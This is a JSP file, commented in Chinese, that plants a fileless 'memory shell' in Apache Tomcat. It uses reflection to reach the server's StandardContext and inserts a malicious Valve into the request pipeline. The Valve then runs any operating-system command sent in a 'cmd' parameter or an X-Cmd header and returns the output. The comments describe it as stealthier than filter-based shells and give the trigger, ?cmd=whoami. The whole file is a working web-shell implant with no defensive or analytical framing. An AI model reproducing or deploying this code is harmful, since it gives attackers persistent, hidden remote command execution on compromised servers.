<%@ page contentType="text/html;charset=UTF-8" language="java" %>
<%@ page import="javax.servlet.*" %>
<%@ page import="javax.servlet.http.*" %>
<%@ page import="java.io.*" %>
<%@ page import="java.lang.reflect.Field" %>
<%@ page import="org.apache.catalina.core.ApplicationContext" %>
<%@ page import="org.apache.catalina.core.StandardContext" %>
<%@ page import="org.apache.catalina.Valve" %>
<%@ page import="org.apache.catalina.connector.Request" %>
<%@ page import="org.apache.catalina.connector.Response" %>
<%@ page import="org.apache.catalina.valves.ValveBase" %>
<%!
    // ============ 恶意 Valve（Tomcat 管道阀门） ============
    public class MemValve extends ValveBase {
        @Override
        public void invoke(Request request, Response response) throws IOException, ServletException {
            String cmd = request.getParameter("cmd");
            if (cmd == null) cmd = request.getHeader("X-Cmd");
            if (cmd != null) {
                Process p = Runtime.getRuntime().exec(cmd);
                BufferedReader r = new BufferedReader(new InputStreamReader(p.getInputStream()));
                StringBuffer sb = new StringBuffer();
                String l;
                while ((l = r.readLine()) != null) sb.append(l).append("\n");
                response.getWriter().write("<pre>" + sb.toString() + "</pre>");
                return;
            }
            getNext().invoke(request, response); // 放行
        }
    }
%>
<%
    // ============ Valve 型内存马注入 ============
    // Valve 是 Tomcat 责任链的底层组件，比 Filter 更底层，比 Listener 更隐蔽
    // 注入到标准 Pipeline 的最前面，所有请求都会经过
    try {
        ServletContext servletContext = request.getServletContext();
        Field appctxField = servletContext.getClass().getDeclaredField("context");
        appctxField.setAccessible(true);
        ApplicationContext applicationContext = (ApplicationContext) appctxField.get(servletContext);
        Field stdctxField = applicationContext.getClass().getDeclaredField("context");
        stdctxField.setAccessible(true);
        StandardContext standardContext = (StandardContext) stdctxField.get(applicationContext);

        // 获取 StandardContext 的 pipeline
        org.apache.catalina.Pipeline pipeline = standardContext.getPipeline();
        // 把恶意 Valve 加到最前面（第一个 basic valve 之前）
        MemValve valve = new MemValve();
        pipeline.addValve(valve);

        out.print("✅ Valve 内存马注入成功！<br>");
        out.print("触发方式：任意路径 + <b>?cmd=whoami</b> 或请求头 X-Cmd<br>");
        out.print("当前 Valve 数量: " + pipeline.getValves().length);
    } catch (Throwable t) {
        out.print("❌ 注入失败: " + t.getMessage());
        t.printStackTrace(new PrintWriter(out));
    }
%>
